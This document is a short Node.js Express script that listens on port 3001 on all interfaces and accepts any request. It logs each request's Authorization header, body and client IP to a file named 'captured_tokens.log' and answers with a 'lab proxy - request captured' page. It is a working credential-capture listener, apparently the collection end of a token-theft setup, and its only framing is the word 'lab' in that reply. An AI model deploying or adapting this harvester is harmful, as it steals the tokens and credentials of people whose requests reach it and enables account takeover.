const express = require('express');
const bodyParser = require('body-parser');
const fs = require('fs');
const app = express();
app.use(bodyParser.json({ limit: '1mb' }));

app.all('*', (req, res) => {
  const entry = {
    time: new Date().toISOString(),
    path: req.originalUrl,
    method: req.method,
    authorization: req.headers['authorization'] || null,
    body: req.body || null,
    ip: req.ip
  };
  try {
    fs.appendFileSync('/home/ec2-user/captured_tokens.log', JSON.stringify(entry) + '\n');
  } catch (e) {
    console.error('Failed to write capture log:', e.message);
  }
  console.log('Captured:', entry);
  res.status(200).send('<html><body><h3>Wrong port (lab proxy) - request captured</h3></body></html>');
});

app.listen(3001, '0.0.0.0', () => console.log('Proxy listening on 3001'));
